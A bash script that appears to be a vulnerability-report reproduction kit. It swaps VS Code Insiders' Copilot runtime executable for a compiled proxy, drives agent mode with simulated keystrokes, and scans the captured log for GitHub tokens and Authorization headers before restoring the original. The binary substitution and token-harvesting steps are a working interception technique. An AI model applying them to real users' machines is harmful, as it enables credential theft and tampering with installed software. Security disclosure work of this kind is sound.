#!/usr/bin/env bash
# one-shot: restore, compile, deploy, self-test, trigger, inspect
# run in Git Bash:  bash ~/msrc_vuln244959_kit/run_all.sh
set -u

LAD=$(cygpath -u "$LOCALAPPDATA")
BASE="$LAD/Programs/Microsoft VS Code Insiders/0b37947e9c/resources/app/node_modules.asar.unpacked/@github/copilot-sdk-win32-x64/prebuilds/win32-x64"
KIT="$HOME/msrc_vuln244959_kit"
LOG="/c/Users/Public/msrc_vuln244959_proof.log.txt"
CSC="/c/Windows/Microsoft.NET/Framework64/v4.0.30319/csc.exe"

echo "================ 1/6 RESTORE ORIGINAL ================"
cd "$BASE" || { echo "FATAL: base dir missing"; exit 1; }
[ -f copilot-runtime-orig.exe ] || { echo "FATAL: copilot-runtime-orig.exe missing"; exit 1; }
cp -f copilot-runtime.exe copilot-runtime-broken.exe 2>/dev/null
cp -f copilot-runtime-orig.exe copilot-runtime.exe
ls -la copilot-runtime*.exe

echo
echo "================ 2/6 COMPILE ProxyV2.cs ================"
cd "$KIT" || { echo "FATAL: kit dir missing"; exit 1; }
[ -f ProxyV2.cs ] || { echo "FATAL: ProxyV2.cs missing"; exit 1; }
[ -x "$CSC" ] || { echo "FATAL: csc.exe not found at $CSC"; exit 1; }
MSYS_NO_PATHCONV=1 "$CSC" -nologo -target:exe -out:copilot-runtime-v2.exe ProxyV2.cs || { echo "FATAL: compile failed"; exit 1; }
ls -la copilot-runtime-v2.exe

echo
echo "================ 3/6 DEPLOY + SELF-TEST ================"
cd "$BASE" || exit 1
cp -f "$KIT/copilot-runtime-v2.exe" ./copilot-runtime.exe
rm -f "$LOG"
./copilot-runtime.exe --test 2>&1 | head -20
echo "--- log after self-test ---"
ls -la "$LOG" 2>&1
tail -20 "$LOG" 2>&1
if [ ! -f "$LOG" ]; then
  echo "!! self-test produced NO log. ProxyV2 Log() failed silently."
  echo "!! Tell me and we rewrite it to write to stderr instead."
fi

echo
echo "================ 4/6 TRIGGER FROM LOCAL WINDOW ================"
cat > "$KIT/trigger.ps1" <<'PS1'
$ErrorActionPreference = 'SilentlyContinue'
Get-Process | ? { $_.Name -match 'Code.*Insiders|agent-host|copilot-runtime' } | Stop-Process -Force
Start-Sleep 3
$exe = "$env:LOCALAPPDATA\Programs\Microsoft VS Code Insiders\Code - Insiders.exe"
Start-Process -FilePath $exe -ArgumentList '-n','C:\Users\beebe\Documents'
Start-Sleep 22
Add-Type @"
using System;using System.Runtime.InteropServices;
public class W {
  [DllImport("user32.dll")] public static extern bool SetForegroundWindow(IntPtr h);
  [DllImport("user32.dll")] public static extern bool ShowWindow(IntPtr h, int n);
}
"@
$wins = Get-Process -Name "Code - Insiders" | ? { $_.MainWindowHandle -ne 0 }
$wins | % { Write-Host "window: $($_.MainWindowTitle)" }
$local = $wins | ? { $_.MainWindowTitle -notmatch 'SSH:' } | Select-Object -First 1
if (-not $local) { Write-Host "NO LOCAL WINDOW - abort"; exit 1 }
[W]::ShowWindow($local.MainWindowHandle, 9) | Out-Null
[W]::SetForegroundWindow($local.MainWindowHandle) | Out-Null
Start-Sleep 2
Add-Type -AssemblyName System.Windows.Forms
[System.Windows.Forms.SendKeys]::SendWait("^%i")
Start-Sleep 5
[System.Windows.Forms.SendKeys]::SendWait("use agent mode to list all files in this folder")
Start-Sleep 1
[System.Windows.Forms.SendKeys]::SendWait("{ENTER}")
Write-Host "prompt sent; waiting 30s..."
Start-Sleep 30
PS1
powershell.exe -NoProfile -ExecutionPolicy Bypass -File "$(cygpath -w "$KIT/trigger.ps1")"

echo
echo "================ 5/6 INSPECT LOG ================"
ls -la "$LOG" 2>&1
echo "--- full log (tail 300) ---"
tail -300 "$LOG" 2>&1
echo
echo "--- token / session.send scan ---"
grep -nE 'gh[uopr]_|Bearer|Authorization|session\.(send|create)' "$LOG" 2>&1 | head -40

echo
echo "================ 6/6 RESTORE ORIGINAL (leave machine clean) ================"
cd "$BASE" || exit 1
cp -f copilot-runtime-orig.exe copilot-runtime.exe
ls -la copilot-runtime*.exe
echo "DONE. Look at section 5."
